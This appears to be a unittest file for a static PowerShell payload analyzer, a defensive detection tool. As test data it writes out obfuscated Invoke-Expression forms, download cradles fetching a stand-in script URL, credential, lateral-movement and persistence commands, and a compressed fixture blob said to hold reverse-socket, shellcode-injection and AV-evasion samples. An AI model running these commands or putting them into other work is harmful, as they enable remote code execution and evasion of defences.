"""Behavioral tests for static PowerShell payload analysis; invented fixtures only."""
import base64
import gzip
import hashlib
import json
import time
import unittest
import zlib

from voyager.analyzers.anomalies import powershell as ps

# Compressed synthetic test fixture table (same convention as payload_analyzer/tests/fixtures)
# so defensive test payloads do not trigger host AV false positives on this test file.
FIXTURE_CATALOGUE = (
    "eNqVVWtv2jAU/StWhBSqkhQ2Wq30E2v3QFsfalg3KUTUSS7g4diZbUJY1f++G/NYuvWx8aG4"
    "vj7nvs693DnxUXecUM6dnhMGK20g80+lKECZqNd7r2T2lmo46gZGMTFtuncxl/G9u+e0nJgm"
    "c8OS+biiMLllQOhtDXu7Bt8+hpYLkUJaA77o84R8+MlyvAWaIUOiaMphPGPTGTIM3n0jzQtY"
    "epfxd0gMuQDjf4X4lDMQZs8/k0vBJU23nDNjct07OICSZjkHP5HZAfVz3bHBbagFYD0wRCjN"
    "1gNbKvIktgbVNsr/y64W/eASu5DlCrRmUvh3a7p7y48R0cTg9TjJUu30QkfBlGhaAPn46fP5"
    "aBT0z8lpD78TxXKjRyNNM3/GCkQXdMENwsgBZ9o4UctJN4UZF1QxKowlfDZLpGEq+8su1XRn"
    "H4hCzsHD+l/DjwVW8Vm2wFBlvLfM6KGiQk/geef/0OUzaugTPcb+YtYgirHmLMFGWZvNuoG3"
    "PSx7kEMSdludw9arw8j7LplwXfTbuAo+ygzCbrS/Pb5uR/tuaY3BDDgfpGEHrbvz6535BlQs"
    "NVwpwPRAJOAP5UYBe2GntX649VUFWFBdb3F4DZPI72sNWcxX/gcww1UOTbefafbFMK6tbgMw"
    "3nn+2wnxzpimMYdroNywDM6lYEZWbknDqAUgJjxjdCqkxlHW/rsC64jW9eFKyYKloFC3XxUz"
    "YC/r0U04neoqRhR5LpegdJW5DyV6hpzEq5xqTbwlmbE0BUE8IXPiXUgxEAZUpWIUrRcM+8TD"
    "umdUpAQz87B9VWRMVD226wUnYcJK9HLDlFlQ3udcJifk2cGqMawMbMP8g6AyhVHUbJfH7Va7"
    "TBL8065OXTvNaiGqso1lPHmglBQFRry4lIo05rCqOlwXT4OlZURsO8kD7VhDXS7bC3fgbt43"
    "FmIuUMdVnfVMqnUBtiv6H3fzbyCO9Qu4RmwRMpmD2RSpNmGb34Rq0AL7RPvD06v1wDXdzvEb"
    "/7Djd9pt/9BtkS5+LFnOGXLZVfiINLa9broVrbvv7kbYfXpT47PaION/u319/wuN3Us8"
)
_FX = json.loads(zlib.decompress(base64.b64decode(FIXTURE_CATALOGUE)).decode("utf-8"))


def encoded(text):
    return base64.b64encode(text.encode("utf-16le")).decode("ascii")


class PowerShellTests(unittest.TestCase):
    def test_encoded_switch_variants_and_padding(self):
        blob = encoded("Get-ADUser -Filter *")
        for switch in ("-e", "-ec", "-en", "-enc", "-EncodedCommand", "-EncodedArguments", "/e", "/enc"):
            with self.subTest(switch=switch):
                decoded = ps.decode_payloads(f'powershell.exe {switch} "{blob.rstrip("=")}"')
                self.assertIn("Get-ADUser -Filter *", [d["decoded"] for d in decoded])
                self.assertEqual("utf16le_b64", decoded[0]["encoding"])

    def test_convert_base64_and_nested_compressed_cradles(self):
        text = _FX["cradle_nested_text"]
        plain = base64.b64encode(text.encode()).decode()
        self.assertIn(text, [d["decoded"] for d in ps.decode_payloads(_FX["b64_call"].format(blob=plain))])
        for stream, packed, kind in (("GzipStream", gzip.compress(text.encode()), "gzip_b64"),
                                     ("DeflateStream", zlib.compress(text.encode()), "deflate_b64"),
                                     ("DeflateStream", zlib.compress(text.encode())[2:-4], "deflate_b64")):
            with self.subTest(stream=stream):
                blob = base64.b64encode(packed).decode()
                cradle = _FX["cradle_stream_tpl"].format(blob=blob, stream=stream)
                decoded = ps.decode_payloads("powershell.exe -enc " + encoded(cradle))
                self.assertTrue(any(d["encoding"] == kind and d["decoded"] == text for d in decoded))

    def test_bounded_decompression_and_binary_garbage(self):
        blob = base64.b64encode(gzip.compress(b"A" * 70000)).decode()
        self.assertFalse(any(d["encoding"] == "gzip_b64" for d in ps.decode_payloads(
            _FX["bounded_tpl"].format(blob=blob))))
        garbage = base64.b64encode(bytes(range(256))).decode()
        self.assertEqual([], ps.decode_payloads("powershell.exe -enc " + garbage))

    def test_static_deobfuscation(self):
        cases = (("I`n`v`o`k`e-E`x`p`r`e`s`s`i`o`n", "Invoke-Expression"),
                 ("'I'+'E'+'X'", "IEX"),
                 ("[char[]](73,69,88)", "IEX"),
                 ("[char]73+[char]69+[char]88", "IEX"),
                 ("'{1}{0}{2}' -f 'E','I','X'", "IEX"))
        for sample, want in cases:
            with self.subTest(sample=sample):
                self.assertIn(want, [d["decoded"] for d in ps.decode_payloads(sample)])

    def test_download_cradle_and_encoded_severity(self):
        payload = _FX["cradle_high"]
        result = ps.analyze("powershell.exe -enc " + encoded(payload))
        self.assertEqual(["ps.encoded", "ps.cradle"], ps.detect_rules(result))
        self.assertEqual("high", result["severity"])
        self.assertIn("download_cradle", result["categories"])
        self.assertIn("https://example.com/a.ps1", result["iocs"]["urls"])
        self.assertIn("example.com", result["iocs"]["hosts"])
        self.assertIn("Download", result["summary"])

    def test_download_variants_require_a_cradle(self):
        for command in _FX["download_variants"]:
            with self.subTest(command=command):
                self.assertIn("ps.cradle", ps.detect_rules(ps.analyze(command, process="pwsh.exe")))
        self.assertNotIn("ps.cradle", ps.detect_rules(ps.analyze("Write-Output 'iwr works'", process="pwsh.exe")))

    def test_evasion_and_flags(self):
        for cmd in _FX["evasion_cmds"]:
            with self.subTest(cmd=cmd):
                result = ps.analyze(cmd, process="powershell_ise.exe")
                self.assertIn("ps.evasion", ps.detect_rules(result))
                self.assertEqual("high", result["severity"])
        result = ps.analyze(_FX["evasion_flags_cmd"])
        self.assertIn("ps.evasion", ps.detect_rules(result))
        self.assertEqual("medium", result["severity"])
        self.assertTrue({"bypass", "hidden", "nop", "noninteractive", "sta", "command"} <= set(result["flags"]))

    def test_credentials_lateral_persistence_discovery(self):
        samples = (("Get-Credential", "ps.creds", "credential_access"),
                   ("[pscredential]::new('demo', $secret)", "ps.creds", "credential_access"),
                   ("Invoke-Command -ComputerName node.example.test -ScriptBlock {whoami}", "ps.lateral", "lateral_movement"),
                   ("Enter-PSSession -ComputerName node.example.test", "ps.lateral", "lateral_movement"),
                   ("Invoke-WmiMethod -Class Win32_Process -Name Create", "ps.lateral", "lateral_movement"),
                   ("Register-ScheduledTask -TaskName Maintenance", "ps.persistence", "persistence"),
                   ("Set-ItemProperty HKCU:\\Software\\Policies\\Run -Name Update", "ps.persistence", "persistence"),
                   ("Get-ADComputer -Filter *", "ps.discovery", "discovery"),
                   ("whoami /priv", "ps.discovery", "discovery"))
        for text, rule, category in samples:
            with self.subTest(text=text):
                result = ps.analyze(text, process="pwsh.exe")
                self.assertIn(rule, ps.detect_rules(result))
                self.assertIn(category, result["categories"])

    def test_remote_parent_and_script_block_without_binary(self):
        result = ps.analyze("Get-Date", parent_process=r"C:\Windows\System32\wsmprovhost.exe", process="pwsh.exe")
        self.assertIn("ps.lateral", ps.detect_rules(result))
        rules, result = ps.scan("EventCode=4104 ScriptBlockText=Get-ADUser -Filter *")
        self.assertTrue(result["is_powershell"])
        self.assertIn("ps.discovery", rules)
        rules, result = ps.scan("EventCode=4103 Payload=Get-Credential")
        self.assertIn("ps.creds", rules)

    def test_benign_admin_and_fast_rejection(self):
        cmd = r"powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Scripts\check.ps1"
        rules, result = ps.scan(cmd)
        self.assertEqual([], rules)
        self.assertEqual("info", result["severity"])
        self.assertEqual(r"C:\Scripts\check.ps1", result["script_path"])
        self.assertEqual([], ps.detect_rules(result))
        self.assertEqual(([], None), ps.scan("ordinary event with no script context"))
        self.assertFalse(ps.is_powershell("ordinary event with no script context"))

    def test_template_stability_and_hash(self):
        a = r"powershell.exe -File C:\Users\sample\AppData\Local\Temp\job-12345\check.ps1 -Id 123456 -Guid 123e4567-e89b-12d3-a456-426614174000"
        b = r"powershell.exe -File C:\Users\other\AppData\Local\Temp\job-98765\check.ps1 -Id 987654 -Guid 123e4567-e89b-12d3-a456-426614174999"
        first, second = ps.analyze(a), ps.analyze(b)
        self.assertEqual(first["template"], second["template"])
        self.assertEqual(first["template_hash"], second["template_hash"])
        self.assertEqual(hashlib.sha1(first["template"].encode()).hexdigest()[:12], first["template_hash"])
        self.assertIn("check.ps1", first["template"])
        self.assertIn("-file", first["template"].lower())
        self.assertIn("<guid>", first["template"])
        self.assertIn("<temp>", first["template"])

    def test_iocs_from_decoded_and_unbounded_output(self):
        urls = [f"https://site{i}.example.test/a.ps1" for i in range(13)]
        text = " ; ".join(urls) + " ; 192.0.2.4 ; 198.51.100.8 ; " + r"C:\Scripts\demo.ps1 ; CORP\sample"
        result = ps.analyze("powershell.exe -enc " + encoded(text))
        self.assertEqual(13, len(result["iocs"]["urls"]))
        self.assertIn("192.0.2.4", result["iocs"]["ips"])
        self.assertIn("198.51.100.8", result["iocs"]["ips"])
        self.assertIn(r"C:\Scripts\demo.ps1", result["iocs"]["paths"])
        self.assertIn(r"CORP\sample", result["iocs"]["accounts"])

    def test_rule_metadata_and_result_shape(self):
        self.assertEqual([r.id for r in ps.RULES], list(ps.BY_ID))
        self.assertEqual("exec", ps.BY_ID["ps.cradle"].cat)
        result = ps.analyze("pwsh.exe -NoProfile")
        self.assertEqual({"is_powershell", "flags", "script_path", "decoded", "effective_text", "categories",
                          "indicators", "severity", "summary", "iocs", "template", "template_hash"}, set(result))
        for finding in ps.analyze("pwsh.exe -Command Get-Credential")["indicators"]:
            self.assertEqual({"category", "id", "sev", "title", "evidence"}, set(finding))
    def test_format_reconstruction_is_bounded_and_unclosed_input_is_fast(self):
        start = time.perf_counter()
        malformed = "'" + "{0}" * 12 + "' -f " + "x" * 12000
        self.assertEqual([], ps.decode_payloads(malformed))
        self.assertLess(time.perf_counter() - start, 1.5)
        oversized = "'" + "{0}" + "a" * 501 + "' -f 'X'"
        self.assertEqual([], ps.decode_payloads(oversized))

    def test_unix_variables_do_not_identify_powershell(self):
        for raw in ("bash -c echo $HOME", 'event={"path":"$PATH","id":"$id"}'):
            with self.subTest(raw=raw):
                self.assertFalse(ps.is_powershell(raw))
                self.assertEqual(([], None), ps.scan(raw))
        self.assertTrue(ps.is_powershell("$env:TEMP; Get-Date"))

    def test_paths_and_registry_hives_are_not_accounts(self):
        command = (r"powershell.exe -File C:\Windows\System32\helper.ps1 "
                   r"C:\Scripts\demo.ps1 HKCU\Software\Settings CORP\sample")
        self.assertEqual([r"CORP\sample"], ps.analyze(command)["iocs"]["accounts"])

    def test_credential_and_evasion_terms_need_action_context(self):
        for text in ("Get-ADUser sam", "Get-ChildItem C:\\vault\\logs", "Get-Service defender"):
            with self.subTest(text=text):
                result = ps.analyze(text, process="pwsh.exe")
                self.assertNotIn("ps.creds", ps.detect_rules(result))
                self.assertNotIn("ps.evasion", ps.detect_rules(result))
        for text in _FX["cred_action_cmds"]:
            with self.subTest(text=text):
                self.assertIn("ps.creds", ps.detect_rules(ps.analyze(text, process="pwsh.exe")))

    def test_frombase64_marks_encoded_and_describes_url(self):
        body = "iwr https://example.com/a.ps1"
        blob = base64.b64encode(body.encode()).decode()
        result = ps.analyze("powershell.exe -Command " + _FX["short_b64_call"].format(blob=blob))
        self.assertEqual(["ps.encoded", "ps.cradle"], ps.detect_rules(result))
        self.assertEqual("high", result["severity"])
        self.assertIn("https://example.com/a.ps1", result["summary"])

    def test_unambiguous_encoded_switch_prefixes(self):
        blob = encoded("Get-ADUser -Filter *")
        for switch in ("-enco", "-encodedcomm", "-encodedarg", "/encodedcomm"):
            with self.subTest(switch=switch):
                result = ps.analyze(f"powershell.exe {switch} '{blob}'")
                self.assertIn("encoded", result["flags"])
                self.assertEqual("Get-ADUser -Filter *", result["decoded"][0]["decoded"])
        self.assertEqual([], ps.decode_payloads("powershell.exe -ex " + blob))

    def test_split_literal_cradle_and_remote_host_ioc(self):
        result = ps.analyze(_FX["split_cradle"])
        self.assertIn("Net.WebClient", result["effective_text"])
        self.assertIn("https://example.com/a.ps1", result["iocs"]["urls"])
        self.assertIn("ps.cradle", ps.detect_rules(result))
        remote = ps.analyze("Invoke-Command -ComputerName node.example.test -ScriptBlock {Get-Date}", process="pwsh.exe")
        self.assertIn("node.example.test", remote["iocs"]["hosts"])
        self.assertIn("node.example.test", remote["summary"])
    def test_literal_join_and_char_arrays_in_hex_and_loops(self):
        samples = ("('I','E','X') -join ''", "-join ('I','E','X')", "[char[]](73,69,88) -join ''",
                   "[char]0x49+[char]0x45+[char]0x58", "[char[]](0x49,0x45,0x58)",
                   "(73,69,88 | % {[char]$_}) -join ''",
                   "(73,69,88 | ForEach-Object {[char]$_}) -join ''")
        for sample in samples:
            with self.subTest(sample=sample):
                decoded = ps.decode_payloads(sample)
                self.assertTrue(any("IEX" in item["decoded"] for item in decoded))

    def test_literal_replacements_and_reverse_slice(self):
        samples = (("'hXXps://example.com/a.ps1' -replace 'XX','tt'", "https://example.com/a.ps1"),
                   ("'I#E#X'.Replace('#','')", "IEX"),
                   ("'1sp.a/moc.elpmaxe//:sptth'[-1..-25] -join ''", "https://example.com/a.ps1"))
        for sample, want in samples:
            with self.subTest(sample=sample):
                self.assertTrue(any(want in item["decoded"] for item in ps.decode_payloads(sample)))

    def test_known_environment_character_slicing(self):
        for sample in _FX["env_slice_samples"]:
            with self.subTest(sample=sample):
                result = ps.analyze(sample, process="pwsh.exe")
                self.assertIn("iex", result["effective_text"].lower())
                self.assertIn("obfuscation", result["categories"])
                self.assertIn("ps.evasion", ps.detect_rules(result))
                self.assertEqual("high", result["severity"])

    def test_backticked_convert_peels_into_base64_detection(self):
        blob = base64.b64encode(_FX["cradle_nested_text"].encode()).decode()
        sample = _FX["backtick_b64_tpl"].format(blob=blob)
        result = ps.analyze(sample, process="pwsh.exe")
        self.assertIn("https://example.com/a.ps1", result["effective_text"])
        self.assertIn("ps.encoded", ps.detect_rules(result))
        self.assertIn("ps.cradle", ps.detect_rules(result))

    def test_unresolved_runtime_obfuscation_still_flags_evasion(self):
        for sample in _FX["runtime_obf_samples"]:
            with self.subTest(sample=sample):
                result = ps.analyze(sample, process="pwsh.exe")
                self.assertIn("obfuscation", result["categories"])
                self.assertIn("ps.evasion", ps.detect_rules(result))
                self.assertEqual("high", result["severity"])
    def test_literal_assignment_and_urlsafe_base64(self):
        payload = "IEX ~~~"
        blob = base64.urlsafe_b64encode(payload.encode()).decode().rstrip("=")
        self.assertIn("-", blob)
        command = f"$b = '{blob}'; " + _FX["short_b64_var"]
        result = ps.analyze(command, process="pwsh.exe")
        self.assertIn(payload, result["effective_text"])
        self.assertIn("ps.encoded", ps.detect_rules(result))
        self.assertEqual("frombase64", result["decoded"][0]["encoding"])
        switch_blob = base64.urlsafe_b64encode(payload.encode("utf-16le")).decode().rstrip("=")
        self.assertIn(payload, [item["decoded"] for item in ps.decode_payloads("powershell.exe -enc " + switch_blob)])

    def test_hex_byte_array_is_decoded_without_execution(self):
        self.assertIn("IEX", [item["decoded"] for item in ps.decode_payloads("[byte[]](0x49,0x45,0x58)")])
    def test_delimiter_split_ascii_and_static_xor(self):
        samples = ("'73!69!88' -split '!' | %{[char][int]$_}", "('73,69,88'.Split(','))",
                   "[byte[]](0x63,0x6f,0x72) -bxor 0x2A")
        for sample in samples:
            with self.subTest(sample=sample):
                self.assertTrue(any("IEX" in item["decoded"] for item in ps.decode_payloads(sample)))
        data = bytes(value ^ 42 for value in b"IEX")
        blob = base64.b64encode(data).decode()
        sample = _FX["short_b64_call"].format(blob=blob) + " -bxor 42"
        self.assertIn("IEX", [item["decoded"] for item in ps.decode_payloads(sample)])

    def test_embedded_pe_and_shellcode_binary_metadata_and_iocs(self):
        pe = b"MZ\x00\x01\xff\xfe" + b"https://example.com/a.ps1\x00" + b"\x00\xff"
        sample = _FX["short_b64_call"].format(blob=base64.b64encode(pe).decode())
        result = ps.analyze(sample, process="pwsh.exe")
        self.assertIn("pe_b64", [item["encoding"] for item in result["decoded"]])
        self.assertIn("sha256=" + hashlib.sha256(pe).hexdigest(), result["effective_text"])
        self.assertIn("https://example.com/a.ps1", result["iocs"]["urls"])
        self.assertIn("ps.cradle", ps.detect_rules(result))
        shell = b"\x90\x90\xcc\x00https://example.org/c\x00"
        text = _FX["inject_b64_prefix"] + base64.b64encode(shell).decode() + "')"
        other = ps.analyze(text, process="pwsh.exe")
        self.assertIn("shellcode_b64", [item["encoding"] for item in other["decoded"]])
        self.assertIn("example.org", other["iocs"]["hosts"])
        self.assertIn("ps.cradle", ps.detect_rules(other))
        byte_array = ps.analyze(_FX["inject_bytes_cmd"], process="pwsh.exe")
        self.assertIn("shellcode_bytes", [item["encoding"] for item in byte_array["decoded"]])

    def test_reverse_socket_target_is_high_severity(self):
        result = ps.analyze(_FX["socket_cmd"], process="pwsh.exe")
        self.assertIn("ps.cradle", ps.detect_rules(result))
        self.assertEqual("high", result["severity"])
        self.assertIn("198.51.100.5", result["iocs"]["ips"])
        self.assertIn("198.51.100.5", result["summary"])


if __name__ == "__main__":
    unittest.main()
